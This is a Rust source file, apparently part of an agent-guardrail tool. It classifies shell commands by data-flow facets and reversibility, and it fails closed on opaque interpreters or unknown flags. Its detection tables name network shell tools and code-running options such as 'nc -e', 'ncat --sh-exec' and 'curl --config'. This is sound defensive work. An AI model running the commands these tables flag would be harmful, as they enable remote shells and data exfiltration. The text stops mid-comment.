//! What a shell command means: the information-flow facets and effect
//! class the shell tables give it, the reason it could not be read when it
//! could not, and the class of each destination it sends data to. The facet
//! and effect types are shared by every tool's derivation.
//!
//! The tables read the Shell record (`sondera-shell-parse`): its simple
//! commands, with their assignments, words and redirections, and its
//! resolved destination. A command is parsed once, by Shell; a command with
//! no recorded parse is parsed by [`shell_effect_of_command`].

use std::collections::BTreeSet;
use std::net::{IpAddr, Ipv4Addr, Ipv6Addr};

use serde::{Deserialize, Serialize};

use sondera_shell_parse::{CommandsUnread, RedirectRecord, ShellRecord, record_shell_command};

/// Information-flow facets an invocation implies.
#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Hash, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum Facet {
    /// Brings content into the agent's context.
    ContextIn,
    /// Sends information out of the agent's boundary.
    Egress,
    /// Changes state outside the agent.
    Mutate,
    /// Runs code.
    Execute,
    /// Hands work to another agent.
    Delegate,
}

impl Facet {
    /// Every facet, so a consumer that names facets cannot miss one.
    pub const ALL: [Self; 5] = [
        Self::ContextIn,
        Self::Egress,
        Self::Mutate,
        Self::Execute,
        Self::Delegate,
    ];

    #[must_use]
    pub const fn as_str(self) -> &'static str {
        match self {
            Self::ContextIn => "context_in",
            Self::Egress => "egress",
            Self::Mutate => "mutate",
            Self::Execute => "execute",
            Self::Delegate => "delegate",
        }
    }
}

/// A set of facets that can only grow.
#[derive(Debug, Clone, PartialEq, Eq, PartialOrd, Ord, Hash, Default, Serialize, Deserialize)]
#[serde(transparent)]
pub struct FacetSet(BTreeSet<Facet>);

impl FacetSet {
    pub fn of(facets: impl IntoIterator<Item = Facet>) -> Self {
        Self(facets.into_iter().collect())
    }

    #[must_use]
    pub fn contains(&self, facet: Facet) -> bool {
        self.0.contains(&facet)
    }

    #[must_use]
    pub fn len(&self) -> usize {
        self.0.len()
    }

    #[must_use]
    pub fn is_empty(&self) -> bool {
        self.0.is_empty()
    }

    pub fn iter(&self) -> impl Iterator<Item = Facet> + '_ {
        self.0.iter().copied()
    }
}

impl FromIterator<Facet> for FacetSet {
    fn from_iter<T: IntoIterator<Item = Facet>>(iter: T) -> Self {
        Self(iter.into_iter().collect())
    }
}

impl Extend<Facet> for FacetSet {
    fn extend<T: IntoIterator<Item = Facet>>(&mut self, iter: T) {
        self.0.extend(iter);
    }
}

impl IntoIterator for FacetSet {
    type Item = Facet;
    type IntoIter = std::collections::btree_set::IntoIter<Facet>;

    fn into_iter(self) -> Self::IntoIter {
        self.0.into_iter()
    }
}

impl<'a> IntoIterator for &'a FacetSet {
    type Item = Facet;
    type IntoIter = std::iter::Copied<std::collections::btree_set::Iter<'a, Facet>>;

    fn into_iter(self) -> Self::IntoIter {
        self.0.iter().copied()
    }
}

/// Classification of an invocation's facets.
///
/// Recorded as module output (Layer 3 derivation); normalizers never carry
/// or infer facets.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(tag = "class", rename_all = "snake_case")]
pub enum FacetClassification {
    /// Classified by Sondera's research tool table.
    Classified {
        facets: FacetSet,
        table_version: u32,
    },
    /// Not classified by the research tool table (`table_version: 0` when no
    /// tool table ran). Under the research `ablation_1a` fail-closed posture
    /// this is treated as every facet; in production, unknown or unavailable
    /// facts can never support a permit and the policy author decides whether
    /// they deny.
    Unknown {
        #[serde(default)]
        table_version: u32,
    },
}

impl Default for FacetClassification {
    fn default() -> Self {
        Self::Unknown { table_version: 0 }
    }
}

impl FacetClassification {
    /// Apply an untrusted hint, such as an MCP annotation. Hints only add
    /// facets; nothing removes one.
    #[must_use]
    pub fn tightened(self, hint: &FacetSet) -> Self {
        match self {
            Self::Classified {
                mut facets,
                table_version,
            } => {
                facets.0.extend(hint.0.iter().copied());
                Self::Classified {
                    facets,
                    table_version,
                }
            }
            Self::Unknown { table_version } => Self::Unknown { table_version },
        }
    }

    /// Whether policy must treat the invocation as carrying `facet`: a
    /// classified set containing it, or an unknown classification.
    #[must_use]
    pub fn may_have(&self, facet: Facet) -> bool {
        match self {
            Self::Classified { facets, .. } => facets.contains(facet),
            Self::Unknown { .. } => true,
        }
    }
}

/// Reversibility class.
#[derive(Debug, Clone, Copy, Default, PartialEq, Eq, Hash, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum EffectClass {
    Idempotent,
    Reversible,
    Compensable,
    Irreversible,
    #[default]
    Unknown,
}

impl EffectClass {
    /// The class decisions use: unknown counts as irreversible.
    #[must_use]
    pub const fn effective(self) -> Self {
        match self {
            Self::Unknown => Self::Irreversible,
            other => other,
        }
    }

    #[must_use]
    pub const fn as_str(self) -> &'static str {
        match self {
            Self::Idempotent => "idempotent",
            Self::Reversible => "reversible",
            Self::Compensable => "compensable",
            Self::Irreversible => "irreversible",
            Self::Unknown => "unknown",
        }
    }
}

/// The version of the tool tables: these shell tables and every format's
/// tool tables. Any change to either bumps it, and the tool-table digest
/// pins it.
pub const TOOL_TABLE_VERSION: u32 = 18;

/// Why [`classify_shell_detail`] refused to classify a shell command and fell
/// back to [`FacetClassification::Unknown`].
#[non_exhaustive]
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum ParseGap {
    /// Command contains `$VAR`, `$(...)`, backticks, or process substitution.
    ShellExpansion,
    /// Unquoted backslash escape or unclosed quote. Retired at table
    /// version 18, when the tables began reading the recorded parse, which
    /// removes quoting and escapes as the shell does; it stays so outputs
    /// recorded earlier still decode.
    BackslashOrUnclosedQuote,
    /// Leading environment variable assignment outside [`INERT_ENV_VARS`].
    NonInertEnvAssignment,
    /// Unrecognized or malformed option on a command prefix (`sudo`, `env`, `timeout`, etc.).
    UnknownPrefixOption,
    /// Command invokes an interpreter, remote shell, or other opaque program.
    OpaqueProgram,
    /// Command invokes a program path or name not in the frozen tool table.
    UnknownProgram,
    /// Command uses a flag or subcommand that may execute code or mutate state opaquely.
    UnsupportedFlags,
    /// `sed` script could not be parsed or contains shell execution (`e` / `s///e`).
    UnparseableSedScript,
    /// The recorded parse is incomplete: a syntax error, a truncated walk, a
    /// capped re-parse, or no parse at all.
    IncompleteParse,
    /// The command holds a construct the tables do not read: a subshell, a
    /// group, a loop, a conditional, a `case` or a function definition.
    UnsupportedConstruct,
    /// The command's simple commands were too large to record.
    CommandsOverBudget,
}

impl ParseGap {
    /// The reason's stored name, as it serializes.
    #[must_use]
    pub const fn as_str(self) -> &'static str {
        match self {
            Self::ShellExpansion => "shell_expansion",
            Self::BackslashOrUnclosedQuote => "backslash_or_unclosed_quote",
            Self::NonInertEnvAssignment => "non_inert_env_assignment",
            Self::UnknownPrefixOption => "unknown_prefix_option",
            Self::OpaqueProgram => "opaque_program",
            Self::UnknownProgram => "unknown_program",
            Self::UnsupportedFlags => "unsupported_flags",
            Self::UnparseableSedScript => "unparseable_sed_script",
            Self::IncompleteParse => "incomplete_parse",
            Self::UnsupportedConstruct => "unsupported_construct",
            Self::CommandsOverBudget => "commands_over_budget",
        }
    }
}

pub const PATH_KEYS: &[&str] = &[
    "file_path",
    "absolute_path",
    "path",
    "filename",
    "file",
    "notebook_path",
];

/// Programs whose effect the table knows, by the facets they add beside
/// `Execute`, and whether that effect can be undone.
#[derive(Clone, Copy)]
pub struct Program {
    pub facets: &'static [Facet],
    pub effect: EffectClass,
}

pub const READS: Program = Program {
    facets: &[Facet::ContextIn],
    effect: EffectClass::Idempotent,
};
pub const WRITES: Program = Program {
    facets: &[Facet::Mutate],
    effect: EffectClass::Compensable,
};
pub const DESTROYS: Program = Program {
    facets: &[Facet::Mutate],
    effect: EffectClass::Irreversible,
};
pub const SENDS: Program = Program {
    facets: &[Facet::ContextIn, Facet::Egress],
    effect: EffectClass::Irreversible,
};
pub const PURE: Program = Program {
    facets: &[],
    effect: EffectClass::Idempotent,
};
/// Downloads: reads from the network into local files.
pub const FETCHES: Program = Program {
    facets: &[Facet::ContextIn, Facet::Egress, Facet::Mutate],
    effect: EffectClass::Irreversible,
};

/// Messages and posts: information leaves the agent's boundary.
pub const MESSAGES: Program = Program {
    facets: &[Facet::Egress],
    effect: EffectClass::Irreversible,
};
/// Payments and grants of access to another party.
pub const TRANSFERS: Program = Program {
    facets: &[Facet::Egress, Facet::Mutate],
    effect: EffectClass::Irreversible,
};
/// Settings another call of the same tool flips back.
pub const TOGGLES: Program = Program {
    facets: &[Facet::Mutate],
    effect: EffectClass::Reversible,
};
/// Reads that also mark what they read, such as unread mail.
pub const READS_AND_MARKS: Program = Program {
    facets: &[Facet::ContextIn, Facet::Mutate],
    effect: EffectClass::Compensable,
};
/// A hand-off of the conversation to another agent or a human.
pub const HANDS_OFF: Program = Program {
    facets: &[Facet::Delegate],
    effect: EffectClass::Unknown,
};
/// Embedded script interpreters whose code may execute and mutate state.
pub const INTERPRETER: Program = Program {
    facets: &[Facet::Execute, Facet::Mutate],
    effect: EffectClass::Unknown,
};
/// Submission / finalization tools that execute and hand results off irreversibly.
pub const SUBMITS: Program = Program {
    facets: &[Facet::Execute, Facet::Egress],
    effect: EffectClass::Irreversible,
};

/// Environment variables that only affect locale, display formatting, or
/// non-interactive prompts; any other leading assignment (such as `LD_PRELOAD`,
/// `PATH`, `GIT_EXTERNAL_DIFF`, `GIT_CONFIG_COUNT`, `PYTHONPATH`) fails closed
/// as [`FacetClassification::Unknown`].
const INERT_ENV_VARS: &[&str] = &[
    "LANG",
    "LC_ALL",
    "LC_CTYPE",
    "LC_COLLATE",
    "LC_NUMERIC",
    "LC_TIME",
    "TZ",
    "NO_COLOR",
    "CLICOLOR",
    "FORCE_COLOR",
    "TERM",
    "COLUMNS",
    "LINES",
    "CI",
    "DEBIAN_FRONTEND",
];

fn is_inert_assignment(word: &str) -> bool {
    let Some((name, _)) = word.split_once('=') else {
        return false;
    };
    // Append (`NAME+=value`) is never inert, even for allowlisted names.
    !name.ends_with('+') && is_assignment(word) && INERT_ENV_VARS.contains(&name)
}

/// Programs whose effect does not depend on their arguments. Programs
/// whose arguments change their effect are read by [`program_class`];
/// programs that can run commands or edit files from a script the parser
/// cannot see through (`awk`, `less`) are in [`OPAQUE`].
const PROGRAMS: &[(&[&str], Program)] = &[
    (
        &[
            "cat",
            "head",
            "tail",
            "grep",
            "egrep",
            "fgrep",
            "rg",
            "ag",
            "fd",
            "ls",
            "wc",
            "diff",
            "stat",
            "file",
            "jq",
            "cut",
            "tr",
            "column",
            "nl",
            "od",
            "hexdump",
            "strings",
            "md5sum",
            "sha256sum",
            "shasum",
            "du",
            "df",
            "ps",
            "printenv",
            "which",
            "whereis",
            "whoami",
            "id",
            "uname",
            "realpath",
            "readlink",
            "basename",
            "dirname",
        ],
        READS,
    ),
    (
        &[
            "echo", "printf", "pwd", "true", "false", "test", "[", "sleep", "cd",
        ],
        PURE,
    ),
    (
        &[
            "mkdir", "touch", "cp", "mv", "ln", "chmod", "chown", "tee", "patch", "install",
        ],
        WRITES,
    ),
    (
        &[
            "rm", "rmdir", "shred", "dd", "truncate", "kill", "pkill", "killall",
        ],
        DESTROYS,
    ),
    (&["wget"], FETCHES),
    (&["nc", "ncat", "netcat"], SENDS),
];

/// `git` subcommands whose effect does not depend on their arguments;
/// `branch` and `tag` are read by [`git`].
const GIT: &[(&[&str], Program)] = &[
    (
        &[
            "status",
            "log",
            "diff",
            "show",
            "blame",
            "rev-parse",
            "ls-files",
            "grep",
        ],
        READS,
    ),
    (
        &[
            "add",
            "commit",
            "checkout",
            "switch",
            "restore",
            "merge",
            "rebase",
            "stash",
            "apply",
            "mv",
            "init",
            "cherry-pick",
        ],
        WRITES,
    ),
    (&["rm", "clean", "reset"], DESTROYS),
    (&["send-email"], SENDS),
    (&["push", "clone", "fetch", "pull"], FETCHES),
];

/// Words that run their arguments as a command.
const PREFIXES: &[&str] = &[
    "env", "sudo", "time", "nohup", "nice", "command", "builtin", "exec", "timeout",
];
/// Words that run text the parser cannot see: interpreters, remote-shell
/// clients, and programs whose own script or interactive commands can run a
/// shell or write a file (`awk`'s `system()`, `less`'s `!`, `ssh`'s remote
/// commands and `-o ProxyCommand`, `socat`'s `EXEC:` address, the `!` escape
/// of `ftp`, `sftp` and `telnet`).
const OPAQUE: &[&str] = &[
    "eval", "source", ".", "xargs", "bash", "sh", "zsh", "fish", "python", "python3", "node",
    "perl", "ruby", "awk", "gawk", "mawk", "nawk", "less", "more", "ssh", "socat", "sftp", "ftp",
    "telnet",
];

/// The argument keys a shell call's working directory is read from, first
/// present wins, before the session's `cwd`.
pub const SHELL_CWD_KEYS: &[&str] = &["cwd", "working_dir", "workdir", "dir_path"];

/// The argument keys a shell tool's command is read from, first present
/// wins. `keystrokes` is terminal input sent as typed (a terminal tool's
/// command line); it is read only when neither `command` nor `cmd` is.
pub const SHELL_COMMAND_KEYS: &[&str] = &["command", "cmd", "keystrokes"];

/// The argument keys an editor tool's file content (`create`), replaced
/// text and new text are read from, first present wins: Anthropic's
/// `text_editor` keys first, then the spellings other recorders use.
pub const EDITOR_CONTENT_KEYS: &[&str] = &["file_text", "content", "text"];
pub const EDITOR_OLD_KEYS: &[&str] = &["old_str", "old_string", "oldText"];
pub const EDITOR_NEW_KEYS: &[&str] = &["new_str", "new_string", "newText", "new_source", "content"];

/// The argument keys a fetch tool's URL is read from.
pub const FETCH_URL_KEYS: &[&str] = &["url", "uri", "link"];
/// The argument key a fetch tool's reading prompt is read from.
pub const FETCH_PROMPT_KEY: &str = "prompt";

fn worse(a: EffectClass, b: EffectClass) -> EffectClass {
    let rank = |e: EffectClass| match e {
        EffectClass::Idempotent => 0,
        EffectClass::Reversible => 1,
        EffectClass::Compensable => 2,
        EffectClass::Irreversible => 3,
        EffectClass::Unknown => 4,
    };
    if rank(b) > rank(a) { b } else { a }
}

/// Bare program names and standard system binary directories only; any
/// other path (such as `./ls` or `/tmp/evil/cat`) is unknown.
fn resolve_program(program: &str) -> Option<&str> {
    if !program.contains('/') {
        return Some(program);
    }
    for prefix in ["/bin/", "/usr/bin/", "/sbin/", "/usr/sbin/"] {
        if let Some(name) = program.strip_prefix(prefix)
            && !name.is_empty()
            && !name.contains('/')
        {
            return Some(name);
        }
    }
    None
}

/// Whether `word` is a `timeout` duration (`10`, `2.5`, `30s`, `1m`).
fn is_duration(word: &str) -> bool {
    let number = word.strip_suffix(['s', 'm', 'h', 'd']).unwrap_or(word);
    !number.is_empty()
        && number
            .parse::<f64>()
            .is_ok_and(|n| n.is_finite() && n >= 0.0)
}

/// Consume options belonging to `prefix`, returning `None` when an
/// unrecognized or malformed option could hide the real command or alter
/// execution.
fn consume_prefix<'a>(
    prefix: &str,
    rest: &mut std::iter::Peekable<impl Iterator<Item = &'a str>>,
) -> Option<()> {
    let (bool_flags, value_flags, takes_duration): (&[&str], &[&str], bool) = match prefix {
        "sudo" => (
            &[
                "-n",
                "--non-interactive",
                "-E",
                "--preserve-env",
                "-H",
                "--set-home",
                "-P",
                "--preserve-groups",
                "-S",
                "--stdin",
                "-b",
                "--background",
                "-k",
                "--reset-timestamp",
                "-K",
                "--remove-timestamp",
                "-v",
                "--validate",
            ],
            &[
                "-u",
                "--user",
                "-g",
                "--group",
                "-C",
                "--close-from",
                "-D",
                "--chdir",
                "-h",
                "--host",
                "-p",
                "--prompt",
                "-r",
                "--role",
                "-t",
                "--type",
                "-T",
                "--command-timeout",
                "-U",
                "--other-user",
                "-a",
                "--auth-type",
                "-c",
                "--login-class",
            ],
            false,
        ),
        "env" => (
            &[
                "-i",
                "--ignore-environment",
                "-0",
                "--null",
                "-v",
                "--debug",
                "-",
            ],
            &["-u", "--unset", "-C", "--chdir", "-a", "--argv0"],
            false,
        ),
        "timeout" => (
            &["--preserve-status", "--foreground", "-v", "--verbose"],
            &["-k", "--kill-after", "-s", "--signal"],
            true,
        ),
        "nice" => (&[], &["-n", "--adjustment"], false),
        "nohup" | "builtin" => (&[], &[], false),
        "time" | "command" => (&["-p"], &[], false),
        "exec" => (&["-c", "-l"], &["-a"], false),
        _ => return None,
    };
    while let Some(&word) = rest.peek() {
        if word == "--" {
            rest.next();
            break;
        }
        if !word.starts_with('-') || (word == "-" && !bool_flags.contains(&"-")) {
            break;
        }
        if bool_flags.contains(&word) {
            rest.next();
            continue;
        }
        if value_flags.contains(&word) {
            rest.next();
            rest.next()?;
            continue;
        }
        if let Some((name, _)) = word.split_once('=')
            && (value_flags.contains(&name) || (prefix == "sudo" && name == "--preserve-env"))
        {
            rest.next();
            continue;
        }
        if prefix == "nice"
            && let Some(num) = word.strip_prefix('-')
            && !num.is_empty()
            && num.bytes().all(|b| b.is_ascii_digit())
        {
            rest.next();
            continue;
        }
        return None;
    }
    if takes_duration {
        let duration = rest.next()?;
        if !is_duration(duration) {
            return None;
        }
    }
    Some(())
}

/// Classify a shell command into its facets and effect class, returning a
/// structured [`ParseGap`] reason whenever any part of the command is beyond
/// the frozen tool table. The command is parsed here; [`classify_record`]
/// reads a parse already recorded.
///
/// # Errors
/// As [`classify_record`].
pub fn classify_shell_detail(command: &str) -> Result<(FacetSet, EffectClass), ParseGap> {
    classify_record(&record_shell_command(command))
}

/// Classify the command a Shell `record` holds into its facets and effect
/// class, reading the simple commands the parse recorded
/// ([`ShellRecord::commands`]); the command is not parsed again.
///
/// # Errors
/// Returns [`ParseGap`] when the recorded parse is incomplete, its commands
/// were not recorded, or a command uses shell expansions, unknown programs
/// or flags, or an opaque interpreter.
pub fn classify_record(record: &ShellRecord) -> Result<(FacetSet, EffectClass), ParseGap> {
    if !record.ok {
        return Err(ParseGap::IncompleteParse);
    }
    match record.commands_unread {
        Some(CommandsUnread::Compound) => return Err(ParseGap::UnsupportedConstruct),
        Some(CommandsUnread::Expansion) => return Err(ParseGap::ShellExpansion),
        Some(CommandsUnread::OverBudget) => return Err(ParseGap::CommandsOverBudget),
        None => {}
    }
    let mut facets = vec![Facet::Execute];
    let mut effect = EffectClass::Idempotent;
    for command in &record.commands {
        let mut rest = command.words.iter().map(String::as_str).peekable();
        let mut saw_env = false;
        loop {
            while let Some(w) = rest.next_if(|w| is_assignment(w)) {
                if !is_inert_assignment(w) {
                    return Err(ParseGap::NonInertEnvAssignment);
                }
            }
            let Some(&head) = rest.peek() else {
                break;
            };
            let resolved = resolve_program(head).ok_or(ParseGap::UnknownProgram)?;
            if !PREFIXES.contains(&resolved) {
                break;
            }
            if resolved == "env" {
                saw_env = true;
            }
            rest.next();
            consume_prefix(resolved, &mut rest).ok_or(ParseGap::UnknownPrefixOption)?;
        }
        let args: Vec<&str> = rest.collect();
        if let Some(&program) = args.first() {
            let program = resolve_program(program).ok_or(ParseGap::UnknownProgram)?;
            if OPAQUE.contains(&program) {
                return Err(ParseGap::OpaqueProgram);
            }
            let found = program_class(program, &args[1..])?;
            facets.extend(found.facets);
            effect = worse(effect, found.effect);
        } else if saw_env {
            // Bare `env` (or `env -0`, `env -i`) dumps environment variables
            // to stdout rather than executing a pure no-op.
            facets.push(Facet::ContextIn);
        }
        for redirect in &command.redirects {
            if is_bash_network_target(&redirect.target) {
                facets.push(Facet::ContextIn);
                facets.push(Facet::Egress);
                effect = worse(effect, EffectClass::Irreversible);
            } else if writes_file(redirect) {
                facets.push(Facet::Mutate);
                effect = worse(effect, EffectClass::Compensable);
            }
        }
    }
    Ok((FacetSet::of(facets), effect))
}

/// A shell command's facets and effect class, or `None` when any part of
/// it is beyond the table.
#[must_use]
pub fn shell_class(command: &str) -> Option<(FacetSet, EffectClass)> {
    classify_shell_detail(command).ok()
}

/// Whether `curl` arguments select a mutating HTTP method via `-X`/`--request`
/// (`POST`, `PUT`, `PATCH`, `DELETE`, or any unrecognized method).
fn curl_mutating_request(args: &[&str]) -> bool {
    let mut iter = args.iter().copied();
    while let Some(arg) = iter.next() {
        let method = if arg == "-X" {
            iter.next()
        } else if let Some(rest) = arg.strip_prefix("-X") {
            Some(rest)
        } else if let Some(name) = arg.strip_prefix("--") {
            let (opt, val) = name
                .split_once('=')
                .map_or((name, None), |(o, v)| (o, Some(v)));
            if opt.len() >= 2 && "request".starts_with(opt) {
                val.or_else(|| iter.next())
            } else {
                None
            }
        } else {
            None
        };
        if let Some(m) = method
            && !matches!(m.to_ascii_uppercase().as_str(), "GET" | "HEAD" | "OPTIONS")
        {
            return true;
        }
    }
    false
}

/// The effect of `program` run with `args`, or a [`ParseGap`] when the table
/// does not know the program or cannot see what its arguments make it do.
fn program_class(program: &str, args: &[&str]) -> Result<Program, ParseGap> {
    let flagged = |short: &[char], long: &[&str]| args.iter().any(|a| has_flag(a, short, long));
    let positional = || args.iter().filter(|a| !a.starts_with('-')).count();
    match program {
        "git" => git(args).ok_or(ParseGap::UnsupportedFlags),
        "sed" => sed(args),
        "find" => find(args).ok_or(ParseGap::UnsupportedFlags),
        // `export` mutates environment variables; only inert allowlisted
        // assignments are pure, everything else fails closed. `set` always
        // fails closed.
        "export" => (!args.is_empty() && args.iter().all(|a| is_inert_assignment(a)))
            .then_some(PURE)
            .ok_or(ParseGap::NonInertEnvAssignment),
        "set" => Err(ParseGap::UnsupportedFlags),
        // `fd -x`, `rg --pre`, `sort --compress-program`, `scp -o/-S/-F` and
        // `rsync -e/--rsh/--rsync-path` can run an arbitrary program.
        "fd" if flagged(&['x', 'X'], &["--exec", "--exec-batch"]) => {
            Err(ParseGap::UnsupportedFlags)
        }
        "rg" if flagged(&[], &["--pre"]) => Err(ParseGap::UnsupportedFlags),
        "sort" if flagged(&[], &["--compress-program"]) => Err(ParseGap::UnsupportedFlags),
        "scp" if flagged(&['o', 'S', 'F'], &[]) => Err(ParseGap::UnsupportedFlags),
        "scp" => Ok(FETCHES),
        "rsync" if flagged(&['e'], &["--rsh", "--rsync-path"]) => Err(ParseGap::UnsupportedFlags),
        "rsync" => Ok(FETCHES),
        // `nc -e`, `ncat -c/--sh-exec/--lua-exec` run a program on connect.
        "nc" | "ncat" | "netcat"
            if flagged(&['e', 'c'], &["--exec", "--sh-exec", "--lua-exec"]) =>
        {
            Err(ParseGap::UnsupportedFlags)
        }
        // `curl -K`/`--config` reads arbitrary flags (including `-o` file writes)
        // from a config file or stdin, so it fails closed.
        "curl" if flagged(&['K'], &["--config"]) => Err(ParseGap::UnsupportedFlags),
        "curl" => Ok(
            if flagged(
                &['o', 'O', 'T', 'D', 'c', 'd', 'F'],
                &[
                    "--output",
                    "--output-dir",
                    "--remote-name",
                    "--remote-name-all",
                    "--upload-file",
                    "--dump-header",
                    "--cookie-jar",
                    "--data",
                    "--data-raw",
                    "--data-binary",
                    "--data-urlencode",
                    "--data-ascii",
                    "--json",
                    "--form",
                    "--form-string",
                ],
            ) || curl_mutating_request(args)
            {
                FETCHES
            } else {
                SENDS
            },
        ),
        "sort" if flagged(&['o'], &["--output"]) => Ok(WRITES),
        "tree" if flagged(&['o'], &[]) => Ok(WRITES),
        "yq" if flagged(&['i'], &["--inplace"]) => Ok(WRITES),
        "date" if flagged(&['s'], &["--set"]) => Ok(DESTROYS),
        // A second operand is the file the output is written to.
        "uniq" | "xxd" if positional() >= 2 => Ok(WRITES),
        "hostname" if positional() >= 1 => Ok(DESTROYS),
        "sort" | "tree" | "yq" | "date" | "uniq" | "xxd" | "hostname" => Ok(READS),
        _ => PROGRAMS
            .iter()
            .find(|(names, _)| names.contains(&program))
            .map(|(_, p)| *p)
            .ok_or(ParseGap::UnknownProgram),
    }
}

/// Whether `arg` is one of the short flags (alone or in a cluster such as
/// `-sSLo`) or long options (alone, as `--name=value`, or as a GNU long-option
/// prefix of length `>= 2` such as `--comp=sh` for `--compress-program`).
fn has_flag(arg: &str, short: &[char], long: &[&str]) -> bool {
    if let Some(name) = arg.strip_prefix("--") {
        let name = name.split_once('=').map_or(name, |(n, _)| n);
        return !name.is_empty()
            && long.iter().any(|l| {
                let full = l.trim_start_matches("--");
                full == name || (name.len() >= 2 && full.starts_with(name))
            });
    }
    arg.strip_prefix('-')
        .is_some_and(|cluster| cluster.chars().any(|c| short.contains(&c)))
}

/// Exact long-option match (no GNU prefix abbreviation), used for positive
/// allowlists such as `git branch`/`tag` read-only listing flags.
fn has_exact_long_flag(arg: &str, long: &[&str]) -> bool {
    let Some(name) = arg.strip_prefix("--") else {
        return false;
    };
    let name = name.split_once('=').map_or(name, |(n, _)| n);
    long.iter().any(|l| l.trim_start_matches("--") == name)
}

/// A `git` command: skip recognized global options to locate the subcommand,
/// failing closed on unknown or config-mutating global flags. `branch` and
/// `tag` list when given only listing options, and operands only as `--list`
/// patterns; otherwise they create, rename or delete.
fn git(args: &[&str]) -> Option<Program> {
    const BOOL_GLOBAL: &[&str] = &[
        "-p",
        "--paginate",
        "-P",
        "--no-pager",
        "--no-replace-objects",
        "--bare",
        "--literal-pathspecs",
        "--glob-pathspecs",
        "--noglob-pathspecs",
        "--icase-pathspecs",
        "--no-optional-locks",
        "--no-lazy-fetch",
        "--no-advice",
    ];
    // `-C`, `--git-dir`, and `--work-tree` can point git at an attacker-controlled
    // repository config/hooks directory, so they fail closed as Unknown.
    const VALUE_GLOBAL: &[&str] = &["--namespace"];
    let mut i = 0;
    while i < args.len() {
        let word = args[i];
        if !word.starts_with('-') {
            break;
        }
        if BOOL_GLOBAL.contains(&word) {
            i += 1;
            continue;
        }
        if VALUE_GLOBAL.contains(&word) {
            if i + 1 >= args.len() {
                return None;
            }
            i += 2;
            continue;
        }
        if let Some((name, _)) = word.split_once('=')
            && VALUE_GLOBAL.contains(&name)
        {
            i += 1;
            continue;
        }
        return None;
    }
    let &sub = args.get(i)?;
    let rest = &args[i + 1..];
    if rest.iter().any(|a| {
        has_flag(
            a,
            &['O'],
            &[
                "--output",
                "--open-files-in-pager",
                "--upload-pack",
                "--receive-pack",
                "--ext-diff",
            ],
        )
    }) {
        return None;
    }
    if matches!(sub, "clone" | "fetch" | "pull" | "push")
        && rest.iter().any(|a| has_flag(a, &['c', 'u'], &["--config"]))
    {
        return None;
    }
    if matches!(sub, "rebase" | "archive") && rest.iter().any(|a| has_flag(a, &['x'], &["--exec"]))
    {
        return None;
    }
    let deletes = rest.iter().any(|a| has_flag(a, &['d', 'D'], &["--delete"]));
    // Only listing options, and operands only as patterns after `--list`.
    let lists = |listing: &[&str]| {
        let flags = rest
            .iter()
            .filter(|a| a.starts_with('-'))
            .all(|a| (a.starts_with("--") && has_exact_long_flag(a, listing)) || is_list_flag(a));
        let patterns = rest.iter().any(|a| matches!(*a, "-l" | "--list"));
        flags && (patterns || rest.iter().all(|a| a.starts_with('-')))
    };
    match sub {
        "branch" if deletes => Some(DESTROYS),
        "tag" if deletes => Some(DESTROYS),
        "branch"
            if lists(&[
                "--list",
                "--all",
                "--remotes",
                "--verbose",
                "--show-current",
            ]) =>
        {
            Some(READS)
        }
        "tag" if lists(&["--list"]) => Some(READS),
        "branch" | "tag" => Some(WRITES),
        _ => GIT
            .iter()
            .find(|(names, _)| names.contains(&sub))
            .map(|(_, p)| *p),
    }
}

/// The short listing flags `git branch` and `git tag` accept.
fn is_list_flag(arg: &str) -> bool {
    matches!(arg, "-l" | "-a" | "-r" | "-v" | "-vv")
}

/// `find` runs programs with `-exec`, `-execdir`, `-ok` and `-okdir`,
/// deletes with `-delete`, and writes files with `-fprint*` and `-fls`.
fn find(args: &[&str]) -> Option<Program> {
    if args
        .iter()
        .any(|a| matches!(*a, "-exec" | "-execdir" | "-ok" | "-okdir"))
    {
        return None;
    }
    if args.contains(&"-delete") {
        return Some(DESTROYS);
    }
    if args
        .iter()
        .any(|a| matches!(*a, "-fprint" | "-fprint0" | "-fprintf" | "-fls"))
    {
        return Some(WRITES);
    }
    Some(READS)
}

/// `sed` writes with `-i`/`--in-place` and with its `w` command, and runs
/// a shell with its `e` command or `s///e`; a script read from a file
/// (`-f`) is not seen.
fn sed(args: &[&str]) -> Result<Program, ParseGap> {
    let mut scripts = Vec::new();
    let mut in_place = false;
    let mut words = args.iter();
    let mut operands = Vec::new();
    while let Some(&word) = words.next() {
        if word == "--" {
            operands.extend(words.copied());
            break;
        }
        if word.starts_with("--") {
            let val = word.split_once('=').map(|(_, v)| v);
            if has_flag(word, &[], &["--file"]) {
                return Err(ParseGap::UnsupportedFlags);
            }
            if has_flag(word, &[], &["--expression"]) {
                let script = match val {
                    Some(s) => s,
                    None => *words.next().ok_or(ParseGap::UnparseableSedScript)?,
                };
                scripts.push(script);
            } else if has_flag(word, &[], &["--in-place"]) {
                in_place = true;
            } else if has_flag(word, &[], &["--line-length"]) && val.is_none() {
                words.next();
            }
            continue;
        }
        match word {
            "-e" => scripts.push(*words.next().ok_or(ParseGap::UnparseableSedScript)?),
            "-f" => return Err(ParseGap::UnsupportedFlags),
            "-l" => {
                words.next();
            }
            _ if word.starts_with('-') && word.len() > 1 => {
                // `-i` takes the rest of its cluster as a backup suffix,
                // `-e` and `-l` the rest or the next word as their value.
                for (at, flag) in word.char_indices().skip(1) {
                    let rest = &word[at + flag.len_utf8()..];
                    match flag {
                        'i' => {
                            in_place = true;
                            break;
                        }
                        'f' => return Err(ParseGap::UnsupportedFlags),
                        'e' => {
                            scripts.push(if rest.is_empty() {
                                *words.next().ok_or(ParseGap::UnparseableSedScript)?
                            } else {
                                rest
                            });
                            break;
                        }
                        'l' => {
                            if rest.is_empty() {
                                words.next();
                            }
                            break;
                        }
                        _ => {}
                    }
                }
            }
            _ => operands.push(word),
        }
    }
    if scripts.is_empty() {
        scripts.push(operands.first().ok_or(ParseGap::UnparseableSedScript)?);
    }
    let mut writes = in_place;
    for script in scripts {
        writes |= sed_script(script).ok_or(ParseGap::UnparseableSedScript)?;
    }
    Ok(if writes { WRITES } else { READS })
}

/// Skip a POSIX regex bracket expression starting right after the opening `[`.
/// Handles leading `^`, literal `]` as the first element, and POSIX classes
